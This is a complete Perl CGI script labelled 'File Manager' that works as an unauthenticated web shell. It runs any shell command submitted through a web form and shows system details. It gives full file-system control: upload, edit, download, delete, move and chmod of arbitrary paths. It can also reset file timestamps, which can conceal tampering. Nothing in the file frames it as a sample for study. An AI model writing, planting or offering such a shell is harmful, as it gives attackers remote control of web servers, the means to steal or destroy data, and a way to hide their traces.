#!/usr/bin/perl
my $HeaderSent = 0;
my ($me, $dir);
sub url_decode {
    my $s = shift;
    return '' unless defined $s;
    $s =~ tr/+/ /;
    $s =~ s/%([0-9A-Fa-f]{2})/chr(hex($1))/eg;
    return $s;
}
sub url_encode {
    my $s = shift;
    return '' unless defined $s;
    $s =~ s/([^A-Za-z0-9\-_.\/])/sprintf("%%%02X", ord($1))/eg;
    return $s;
}
sub esc {
    my $s = shift;
    return '' unless defined $s;
    $s =~ s/&/&amp;/g;
    $s =~ s/</&lt;/g;
    $s =~ s/>/&gt;/g;
    $s =~ s/"/&quot;/g;
    return $s;
}
sub detaint {
    my $s = shift;
    if (defined $s && $s =~ /^(.*)$/s) { $s = $1; }
    return $s;
}
sub date_to_epoch {
    my $s = shift;
    if (defined $s && $s =~ /^(\d{4})-(\d{1,2})-(\d{1,2})[ ]+(\d{1,2}):(\d{2}):(\d{2})$/) {
        my ($y, $mo, $d, $h, $mi, $se) = ($1, $2, $3, $4, $5, $6);
        my $yy  = $y - ($mo <= 2 ? 1 : 0);
        my $era = int($yy / 400);
        my $yoe = $yy - $era * 400;
        my $mp  = ($mo + 9) % 12;
        my $doy = int((153 * $mp + 2) / 5) + $d - 1;
        my $doe = $yoe * 365 + int($yoe / 4) - int($yoe / 100) + $doy;
        my $days = $era * 146097 + $doe - 719468;
        return $days * 86400 + $h * 3600 + $mi * 60 + $se;
    }
    return undef;
}
sub cmder {
    my $in = detaint($_[0]);
    return '' unless defined $in && length $in;
    $in .= ' 2>&1';
    my $r = eval { `$in` };
    return $r if defined($r) && !$@;
    local $ENV{'PATH'} = '/bin:/usr/bin:/sbin:/usr/sbin:/usr/local/bin:/usr/local/sbin';
    local $ENV{'IFS'};
    local $ENV{'CDPATH'};
    local $ENV{'ENV'};
    local $ENV{'BASH_ENV'};
    $r = eval { `$in` };
    return $r if defined($r) && !$@;
    my $out = '';
    if (open(CMDFH, "$in |")) {
        while (defined(my $l = <CMDFH>)) { $out .= $l; }
        close(CMDFH);
        return $out;
    }
    return "Command execution is not available on this server.";
}
sub html_header {
    print "Content-Type: text/html\r\n\r\n" unless $HeaderSent;
    $HeaderSent = 1;
}
my %GET;
for my $pair (split(/&/, $ENV{'QUERY_STRING'} || '')) {
    my ($k, $v) = split(/=/, $pair, 2);
    next unless defined($k) && length($k);
    $GET{url_decode($k)} = url_decode(defined($v) ? $v : '');
}
my $body = '';
if (($ENV{'REQUEST_METHOD'} || '') eq 'POST') {
    my $len = $ENV{'CONTENT_LENGTH'} || 0;
    read(STDIN, $body, $len) if $len;
}
my $ctype = $ENV{'CONTENT_TYPE'} || '';
my %POST;
my %FILES;
if (($ENV{'REQUEST_METHOD'} || '') eq 'POST' && length($body)) {
    if ($ctype =~ /multipart\/form-data/i) {
        my ($boundary) = $ctype =~ /boundary="?([^";]+)"?/;
        if (defined($boundary) && length($boundary)) {
            for my $part (split(/--\Q$boundary\E/, $body)) {
                next if $part =~ /^--/ || $part !~ /\S/;
                $part =~ s/^\r?\n//;
                my ($head, $content) = split(/\r?\n\r?\n/, $part, 2);
                next unless defined($content);
                $content =~ s/\r?\n$//;
                my ($name) = $head =~ /name="([^"]*)"/;
                next unless defined($name);
                if ($head =~ /filename="([^"]*)"/) {
                    $FILES{$name} = { 'filename' => $1, 'content' => $content };
                } else {
                    $POST{$name} = $content;
                }
            }
        }
    } else {
        for my $pair (split(/&/, $body)) {
            my ($k, $v) = split(/=/, $pair, 2);
            next unless defined($k) && length($k);
            $POST{url_decode($k)} = url_decode(defined($v) ? $v : '');
        }
    }
}
$me = $ENV{'SCRIPT_NAME'} || $ENV{'SCRIPT_FILENAME'} || $0;
my $cwd = '.';
if ($ENV{'SCRIPT_FILENAME'}) {
    $cwd = $ENV{'SCRIPT_FILENAME'};
    $cwd =~ s{[\\/][^\\/]*$}{};
    $cwd = '/' if $cwd eq '';
} elsif ($ENV{'PATH_TRANSLATED'}) {
    $cwd = $ENV{'PATH_TRANSLATED'};
    $cwd =~ s{[\\/][^\\/]*$}{};
    $cwd = '/' if $cwd eq '';
} elsif ($ENV{'PWD'}) {
    $cwd = $ENV{'PWD'};
}
$dir = (defined($GET{'dir'}) && length($GET{'dir'})) ? $GET{'dir'} : $cwd;
$dir =~ s{/+$}{};
$dir = '/' if $dir eq '';
$dir = detaint($dir);
sub full_path {
    my $name = detaint(shift);
    $name = '' unless defined $name;
    return ($dir eq '/' ? '' : $dir) . '/' . $name;
}
sub resolve_target {
    my $t = detaint(shift);
    return '' unless defined $t && length $t;
    if ($t =~ m{^/}) { return $t; }
    return full_path($t);
}
sub self_url {
    return $me . '?dir=' . url_encode($dir);
}
sub breadcrumb {
    my $path = shift;
    my $bc  = '<a href="' . $me . '?dir=/">Root</a>';
    my $cur = '';
    for my $part (split(m{/}, $path)) {
        next unless length $part;
        $cur .= '/' . $part;
        $bc .= ' / <a href="' . $me . '?dir=' . url_encode($cur) . '">' . esc($part) . '</a>';
    }
    return $bc;
}
my $msg = '';
eval {
    my $mode = defined($GET{'mode'}) ? $GET{'mode'} : '';
    my $cmd_out = '';
    if (defined($POST{'command'}) && length($POST{'command'})) {
        $cmd_out = cmder($POST{'command'});
    }
    if ($mode eq 'delete' && defined($GET{'file'}) && length($GET{'file'})) {
        my $t = full_path($GET{'file'});
        my $ok = (-d $t) ? rmdir($t) : unlink($t);
        if ($ok) { $msg = $GET{'file'} . ' deleted successfully.'; }
        else     { $msg = 'Unable to delete ' . $GET{'file'} . '.'; }
    }
    if ($mode eq 'upload' && exists($FILES{'upload_file'})) {
        my $fn = defined($FILES{'upload_file'}{'filename'}) ? $FILES{'upload_file'}{'filename'} : '';
        $fn = detaint($fn);
        $fn =~ s{.*[\\/]}{};
        if (length $fn) {
            my $target = full_path($fn);
            my $updata = defined($FILES{'upload_file'}{'content'}) ? $FILES{'upload_file'}{'content'} : '';
            if (open(UPFH, "> $target")) {
                binmode(UPFH);
                print UPFH $updata;
                close(UPFH);
                $msg = 'File uploaded successfully.';
            } else {
                $msg = 'Unable to upload ' . $fn . '.';
            }
        }
    }
    if ($mode eq 'copy' && defined($GET{'src'}) && length($GET{'src'})) {
        my $src = full_path($GET{'src'});
        my $dst = resolve_target(defined($POST{'dst'}) ? $POST{'dst'} : '');
        if (defined $dst && length $dst) {
            my $ok = 0;
            if (open(CPIN, "< $src")) {
                binmode(CPIN);
                if (open(CPOUT, "> $dst")) {
                    binmode(CPOUT);
                    my $buf = '';
                    while (read(CPIN, $buf, 8192)) { print CPOUT $buf; }
                    close(CPOUT);
                    $ok = 1;
                }
                close(CPIN);
            }
            if ($ok) { $msg = 'File copied successfully.'; }
            else     { $msg = 'Unable to copy ' . $GET{'src'} . '.'; }
        } else {
            html_header();
            print '<html><body>';
            print '<form action="' . self_url() . '&mode=copy&src=' . url_encode($GET{'src'}) . '" method="post">';
            print 'Destination: <input name="dst"><br>';
            print '<input type="submit" value="Copy"></form>';
            print '</body></html>';
            exit 0;
        }
    }
    if ($mode eq 'move' && defined($GET{'src'}) && length($GET{'src'})) {
        my $src = full_path($GET{'src'});
        my $dst = resolve_target(defined($POST{'dst'}) ? $POST{'dst'} : '');
        if (defined $dst && length $dst) {
            if (rename($src, $dst)) { $msg = 'File moved successfully.'; }
            else                    { $msg = 'Unable to move ' . $GET{'src'} . '.'; }
        } else {
            html_header();
            print '<html><body>';
            print '<form action="' . self_url() . '&mode=move&src=' . url_encode($GET{'src'}) . '" method="post">';
            print 'Destination: <input name="dst"><br>';
            print '<input type="submit" value="Move"></form>';
            print '</body></html>';
            exit 0;
        }
    }
    if ($mode eq 'rename' && defined($GET{'old'}) && length($GET{'old'})) {
        my $old = full_path($GET{'old'});
        my $new = resolve_target(defined($POST{'new'}) ? $POST{'new'} : '');
        if (defined $new && length $new) {
            if (rename($old, $new)) { $msg = 'File/Directory renamed successfully.'; }
            else                    { $msg = 'Unable to rename ' . $GET{'old'} . '.'; }
        } else {
            html_header();
            print '<html><body>';
            print '<form action="' . self_url() . '&mode=rename&old=' . url_encode($GET{'old'}) . '" method="post">';
            print 'New name: <input name="new"><br>';
            print '<input type="submit" value="Rename"></form>';
            print '</body></html>';
            exit 0;
        }
    }
    if ($mode eq 'rmdir' && defined($GET{'rm'}) && length($GET{'rm'})) {
        my $t = full_path($GET{'rm'});
        if (rmdir($t)) { $msg = 'Directory removed successfully.'; }
        else           { $msg = 'Unable to remove ' . $GET{'rm'} . '.'; }
    }
    if ($mode eq 'chmod' && defined($GET{'file'}) && length($GET{'file'})) {
        my $t = full_path($GET{'file'});
        my $newmode = detaint(defined($POST{'mode'}) ? $POST{'mode'} : '');
        if (defined $newmode && length $newmode) {
            if (chmod(oct($newmode), $t)) { $msg = 'Permissions changed successfully.'; }
            else                          { $msg = 'Unable to change permissions for ' . $GET{'file'} . '.'; }
        } else {
            my $perm = '0000';
            my @st = stat($t);
            $perm = sprintf('%04o', $st[2] & 07777) if @st;
            html_header();
            print '<html><body>';
            print '<form action="' . self_url() . '&mode=chmod&file=' . url_encode($GET{'file'}) . '" method="post">';
            print 'Current Permission: ' . $perm . '<br>';
            print 'New Permissions (e.g., 0755): <input name="mode"><br>';
            print '<input type="submit" value="Change Permissions"></form>';
            print '</body></html>';
            exit 0;
        }
    }
    if ($mode eq 'touch' && defined($GET{'file'}) && length($GET{'file'})) {
        my $t = full_path($GET{'file'});
        my $date = defined($POST{'date'}) ? $POST{'date'} : '';
        if (defined $date && length $date) {
            my $epoch = date_to_epoch($date);
            if (defined $epoch) {
                if (utime($epoch, $epoch, $t)) { $msg = 'Date changed successfully.'; }
                else                           { $msg = 'Unable to change date for ' . $GET{'file'} . '.'; }
            } else {
                $msg = 'Invalid date format. Use YYYY-MM-DD HH:MM:SS.';
            }
        } else {
            my $cur = 'unknown';
            my @st = stat($t);
            if (@st) {
                my @lt = localtime($st[9]);
                $cur = sprintf('%04d-%02d-%02d %02d:%02d:%02d',
                               $lt[5] + 1900, $lt[4] + 1, $lt[3], $lt[2], $lt[1], $lt[0]);
            }
            html_header();
            print '<html><body>';
            print '<form action="' . self_url() . '&mode=touch&file=' . url_encode($GET{'file'}) . '" method="post">';
            print 'Current Date: ' . $cur . '<br>';
            print 'New Date (e.g., YYYY-MM-DD HH:MM:SS): <input name="date"><br>';
            print '<input type="submit" value="Change Date"></form>';
            print '</body></html>';
            exit 0;
        }
    }
    if ($mode eq 'download' && defined($GET{'file'}) && length($GET{'file'})) {
        my $t = full_path($GET{'file'});
        if (-f $t) {
            my $size = -s $t;
            my $bn = $GET{'file'};
            $bn =~ s{.*[\\/]}{};
            $bn =~ s/[\r\n"]//g;
            print 'Content-Type: application/octet-stream' . "\r\n";
            print 'Content-Disposition: attachment; filename="' . $bn . '"' . "\r\n";
            print 'Content-Length: ' . $size . "\r\n";
            print 'Expires: 0' . "\r\n";
            print 'Cache-Control: must-revalidate' . "\r\n";
            print 'Pragma: public' . "\r\n\r\n";
            $HeaderSent = 1;
            if (open(DLFH, "< $t")) {
                binmode(DLFH);
                binmode(STDOUT);
                my $buf = '';
                while (read(DLFH, $buf, 8192)) { print $buf; }
                close(DLFH);
            }
            exit 0;
        } else {
            $msg = 'File not found.';
        }
    }
    if ($mode eq 'view' && defined($GET{'file'}) && length($GET{'file'})) {
        my $t = full_path($GET{'file'});
        if (-f $t) {
            html_header();
            print '<html><body><pre>';
            if (open(VFH, "< $t")) {
                binmode(VFH);
                while (defined(my $l = <VFH>)) { print esc($l); }
                close(VFH);
            }
            print '</pre></body></html>';
            exit 0;
        } else {
            $msg = 'File not found.';
        }
    }
    if ($mode eq 'edit' && defined($GET{'file'}) && length($GET{'file'})) {
        my $t = full_path($GET{'file'});
        if (-f $t) {
            if (defined($POST{'content'})) {
                if (open(EDFH, "> $t")) {
                    binmode(EDFH);
                    print EDFH $POST{'content'};
                    close(EDFH);
                    $msg = 'File saved successfully.';
                } else {
                    $msg = 'Unable to save file.';
                }
            }
            my $content = '';
            if (open(ERFH, "< $t")) {
                binmode(ERFH);
                local $/;
                $content = <ERFH>;
                $content = '' unless defined $content;
                close(ERFH);
            }
            html_header();
            print '<html><body>';
            print '<form action="' . self_url() . '&mode=edit&file=' . url_encode($GET{'file'}) . '" method="post">';
            print '<textarea name="content">' . esc($content) . '</textarea><br>';
            print '<input type="submit" value="Save"></form>';
            print '</body></html>';
            exit 0;
        } else {
            $msg = 'File not found.';
        }
    }
    my $base = self_url();
    html_header();
    print '<html><head><title>File Manager</title>' . "\n";
    print <<'ENDCSS';
<style type="text/css">
    body {
        background: #ffffff;
        color: #666666;
        font-family: Verdana;
        font-size: 11px;
    }
    a:link {
        color: #33CC99;
    }
    a:visited {
        color: #269771;
    }
    a:hover {
        text-decoration: none;
        color: #3399FF;
    }
    table {
        font-size: 11px;
    }
    textarea {
        width: 100%;
        height: 300px;
    }
</style>
ENDCSS
    print '</head><body>' . "\n";
    my $uname = $^O;
    my $ua = cmder('uname -a');
    $ua =~ s/\s+$//;
    $uname = $ua if length $ua;
    $uname = substr($uname, 0, 120);
    print '<i>Uname: ' . esc($uname) . '<br>' . "\n";
    print 'Current directory: ' . esc($dir) . '<br>' . "\n";
    print 'Software: ' . esc($ENV{'SERVER_SOFTWARE'} || 'unknown') . '<br>' . "\n";
    print '<br>' . "\n";
    print 'Path: ' . breadcrumb($dir) . '<br><br>' . "\n";
    print '<form action="' . $base . '" method="post">' . "\n";
    print 'Command: <input type="text" name="command" style="width: 300px;">';
    print '<input type="submit" value="Run">';
    print '</form><br>' . "\n";
    print '<form action="' . $base . '&mode=upload" method="post" enctype="multipart/form-data">' . "\n";
    print 'Local file: <input type="file" name="upload_file">';
    print '<input type="submit" value="Upload">';
    print '</form><br>' . "\n";
    if (defined($POST{'command'}) && length($POST{'command'})) {
        print '<pre>Command Output:' . "\n" . esc($cmd_out) . '</pre><br>' . "\n";
    }
    if (length $msg) {
        print '<p>' . esc($msg) . '</p>' . "\n";
    }
    print '<table width="100%">' . "\n";
    if (opendir(LS, $dir)) {
        my @all = readdir(LS);
        closedir(LS);
        @all = sort @all;
        my @dirs  = ();
        my @files = ();
        for my $e (@all) {
            next if $e eq '.' || $e eq '..';
            my $fp = full_path($e);
            if (-d $fp) { push(@dirs, $e); } else { push(@files, $e); }
        }
        for my $d (@dirs) {
            my $full = full_path($d);
            my $n = 0;
            if (opendir(SUB, $full)) {
                while (defined(my $it = readdir(SUB))) {
                    $n++ if $it ne '.' && $it ne '..';
                }
                closedir(SUB);
            }
            print '<tr><td><a href="' . $me . '?dir=' . url_encode($full) . '">' . esc($d) . '</a></td>';
            print '<td>' . $n . ' Items</td>';
            print '<td><a href="' . $base . '&mode=rmdir&rm=' . url_encode($d) . '">Remove directory</a></td>';
            print '<td><a href="' . $base . '&mode=chmod&file=' . url_encode($d) . '">Chmod</a></td>';
            print '<td><a href="' . $base . '&mode=touch&file=' . url_encode($d) . '">Touch</a></td>';
            print '<td><a href="' . $base . '&mode=rename&old=' . url_encode($d) . '">Rename directory</a></td></tr>' . "\n";
        }
        for my $f (@files) {
            my $fp = full_path($f);
            my $sz = -s $fp;
            $sz = defined($sz) ? sprintf('%.2f', $sz / 1024) : '0';
            print '<tr><td>' . esc($f) . '</td>';
            print '<td>' . $sz . ' KB</td>';
            print '<td><a href="' . $base . '&mode=delete&file=' . url_encode($f) . '">Delete</a></td>';
            print '<td><a href="' . $base . '&mode=copy&src=' . url_encode($f) . '">Copy</a></td>';
            print '<td><a href="' . $base . '&mode=move&src=' . url_encode($f) . '">Move</a></td>';
            print '<td><a href="' . $base . '&mode=chmod&file=' . url_encode($f) . '">Chmod</a></td>';
            print '<td><a href="' . $base . '&mode=touch&file=' . url_encode($f) . '">Touch</a></td>';
            print '<td><a href="' . $base . '&mode=rename&old=' . url_encode($f) . '">Rename</a></td>';
            print '<td><a href="' . $base . '&mode=download&file=' . url_encode($f) . '">Download</a></td>';
            print '<td><a href="' . $base . '&mode=view&file=' . url_encode($f) . '">View</a></td>';
            print '<td><a href="' . $base . '&mode=edit&file=' . url_encode($f) . '">Edit</a></td></tr>' . "\n";
        }
    }
    print '</table><br>' . "\n";
    print '</body></html>' . "\n";
};
if ($@) {
    print "Content-Type: text/html\r\n\r\n" unless $HeaderSent;
    $HeaderSent = 1;
    print '<html><body><pre>ERROR: ' . esc($@) . '</pre></body></html>' . "\n";
}
exit 0;
